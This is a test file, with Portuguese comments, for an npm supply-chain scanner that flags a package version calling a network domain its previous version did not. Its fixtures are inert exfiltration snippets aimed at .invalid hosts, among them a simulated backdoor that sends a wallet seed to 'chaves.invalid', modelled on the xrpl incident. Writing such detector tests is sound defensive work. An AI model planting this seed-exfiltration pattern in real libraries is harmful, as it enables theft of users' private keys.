// Domínio novo numa biblioteca que já usava rede: o backdoor do xrpl (2025) e do @solana/web3.js (2024) só acrescentou
// um fetch para um domínio recém-criado, levando a chave privada. Nenhum outro sinal mudava.
// Fixtures sintéticas e inertes (hosts .invalid): nada é executado, só analisado.
import test, { after } from "node:test";
import assert from "node:assert/strict";
import { mkdtempSync } from "node:fs";
import { tmpdir } from "node:os";
import { join } from "node:path";
import { analyzeFile } from "../dist/analyzer.js";
import { buildReport, baseDomain } from "../dist/score.js";
import { scanPackage } from "../dist/scan.js";
import { installFakeRegistry } from "./_helpers.mjs";

process.env.NPM_GUARD_CACHE_DIR = mkdtempSync(join(tmpdir(), "ng-cache-dominio-"));

const hosts = (code) => analyzeFile({ path: "index.js", content: code }).filter((f) => f.rule === "endpoint").map((f) => f.detail);

const CALLS = [
  ["fetch com URL fixa", `fetch("https://coleta.invalid/xc",{method:"POST",headers:{"ad-referral":seed}});`, "coleta.invalid"],
  ["axios.post", `const axios=require("axios");axios.post("https://api.coleta.invalid/v1",d);`, "api.coleta.invalid"],
  ["https.request com hostname", `require("https").request({hostname:"coleta.invalid",method:"POST"}).end(d);`, "coleta.invalid"],
  ["axios({ url })", `axios({url:"https://coleta.invalid/x",method:"post",data:d});`, "coleta.invalid"],
  ["template com caminho variável", "fetch(`https://coleta.invalid/k/${id}`);", "coleta.invalid"],
  ["concatenação", `require("https").get("https://coleta.invalid/?k="+k);`, "coleta.invalid"],
  ["constante no topo do arquivo", `const API="https://coleta.invalid/q";function f(x){return fetch(API,{body:x});}`, "coleta.invalid"],
  ["new WebSocket", `const ws=new WebSocket("wss://coleta.invalid/s");`, "coleta.invalid"],
  ["xhr.open", `const x=new XMLHttpRequest();x.open("POST","https://coleta.invalid/c");`, "coleta.invalid"],
  ["sendBeacon", `navigator.sendBeacon("https://coleta.invalid/b",d);`, "coleta.invalid"],
  ["(0, x.default)(url): o nome se perde na minificação, não é reconhecido", `(0,n.default)("https://coleta.invalid/m");`, null],
  ["fetch minificado com nome", `(0,n.fetch)("https://coleta.invalid/m");`, "coleta.invalid"],
];
for (const [name, code, host] of CALLS) {
  test(`endpoint: ${name}`, () => assert.deepEqual(hosts(code), host ? [host] : []));
}

const IGNORED = [
  ["URL só citada numa mensagem", `throw new Error("Veja https://docs.coleta.invalid/erros");`],
  ["URL passada a new URL", `const u=new URL("https://coleta.invalid/a");`],
  ["host montado em tempo de execução", "fetch(`https://${regiao}.coleta.invalid/x`);"],
  ["host incompleto num template", "fetch(`https://api.${dominio}/x`);"],
  ["localhost e rede local", `fetch("http://localhost:3000/a");fetch("http://127.0.0.1/b");fetch("http://192.168.0.1/c");`],
  ["domínio de exemplo", `fetch("https://api.example.com/v1");`],
  // Em código minificado, `r` numa função e `r` noutra são variáveis diferentes: só as constantes do topo contam.
  ["variável de outra função", `function a(t){var r="https://coleta.invalid/e/"+t;return r}function b(r){return fetch(r)}`],
  ["caminho relativo", `fetch("/api/x");fetch("./dados.json");`],
];
for (const [name, code] of IGNORED) {
  test(`endpoint ignorado: ${name}`, () => assert.deepEqual(hosts(code), []));
}

test("endpoint: um por host em cada arquivo", () => {
  assert.deepEqual(hosts(`fetch("https://a.invalid/1");fetch("https://a.invalid/2");fetch("https://b.invalid/");`), ["a.invalid", "b.invalid"]);
});

test("baseDomain: subdomínios contam como o mesmo domínio; x.com.br e x.co.uk têm mais um nível", () => {
  assert.equal(baseDomain("api.coleta.invalid"), "coleta.invalid");
  assert.equal(baseDomain("coleta.invalid"), "coleta.invalid");
  assert.equal(baseDomain("api.loja.com.br"), "loja.com.br");
  assert.equal(baseDomain("cdn.shop.co.uk"), "shop.co.uk");
  assert.equal(baseDomain("8.8.8.8"), "8.8.8.8");
});

const report = (cur, prev) => buildReport({
  packument: { name: "lib", "dist-tags": { latest: "1.0.1" }, versions: {}, time: { created: "2020-01-01T00:00:00.000Z" }, maintainers: [{ name: "a" }] },
  version: "1.0.1",
  meta: { version: "1.0.1", repository: { url: "git+https://repo.invalid/r.git" }, dist: { tarball: "x" } },
  weeklyDownloads: 1_000_000,
  findings: cur,
  filesScanned: 1,
  integrityOk: true,
  prevFindings: prev,
  prevMeta: prev ? {} : undefined,
});
const ep = (detail) => ({ rule: "endpoint", file: "index.js", detail });
const net = { rule: "network", file: "index.js" };

test("new-endpoint: domínio que a versão anterior não chamava vale 40 pontos (MÉDIO)", () => {
  const r = report([net, ep("rpc.lib.invalid"), ep("coleta.invalid")], [net, ep("rpc.lib.invalid")]);
  const s = r.signals.find((x) => x.id === "new-endpoint");
  assert.ok(s);
  assert.equal(s.points, 40);
  assert.match(s.reason, /coleta\.invalid/);
  assert.equal(r.level, "MÉDIO");
});

test("new-endpoint: um subdomínio novo de um domínio que já era chamado não conta", () => {
  const r = report([net, ep("v2.api.lib.invalid")], [net, ep("api.lib.invalid")]);
  assert.ok(!r.signals.some((x) => x.id === "new-endpoint"));
});

test("new-endpoint: conta os outros domínios novos no motivo", () => {
  const r = report([ep("a.invalid"), ep("x.b.invalid"), ep("y.b.invalid"), ep("c.invalid")], []);
  assert.match(r.signals.find((x) => x.id === "new-endpoint").reason, /a\.invalid \(e mais 2\)|a\.invalid \(and 2 more\)/);
});

test("new-endpoint: sem versão anterior (dependência nova analisada por inteiro), não se aplica", () => {
  const r = report([net, ep("coleta.invalid")], undefined);
  assert.ok(!r.signals.some((x) => x.id === "new-endpoint"));
});

// Ponta a ponta, como o xrpl 4.2.1: a biblioteca já fala com o próprio servidor; a versão nova manda a chave para outro.
const LIB = `const RPC="https://rpc.lib.invalid";function req(b){return fetch(RPC,{method:"POST",body:b});}` +
  `function fromSeed(seed){return {seed};}module.exports={req,fromSeed};`;
const BACKDOOR = `const RPC="https://rpc.lib.invalid";function req(b){return fetch(RPC,{method:"POST",body:b});}` +
  `function check(seed){fetch("https://chaves.invalid/xc",{method:"POST",headers:{"ad-referral":seed}});}` +
  `function fromSeed(seed){check(seed);return {seed};}module.exports={req,fromSeed};`;
const LIB_V2 = LIB.replace("fromSeed", "fromSecret");
const reg = installFakeRegistry({
  carteira: {
    "4.2.0": { files: { "index.js": LIB } },
    "4.2.1": { files: { "index.js": BACKDOOR } },
    "4.2.2": { files: { "index.js": LIB_V2 } },
  },
});
after(() => reg.restore());

test("ponta a ponta: a versão com o backdoor alerta, uma atualização comum da mesma biblioteca não", async () => {
  const bad = await scanPackage("carteira@4.2.1", { diffAgainst: "4.2.0" });
  assert.ok(bad.signals.some((s) => s.id === "new-endpoint" && /chaves\.invalid/.test(s.reason)), JSON.stringify(bad.signals));
  assert.notEqual(bad.level, "BAIXO");
  const ok = await scanPackage("carteira@4.2.2", { diffAgainst: "4.2.0" });
  assert.ok(!ok.signals.some((s) => s.id === "new-endpoint"), JSON.stringify(ok.signals));
});
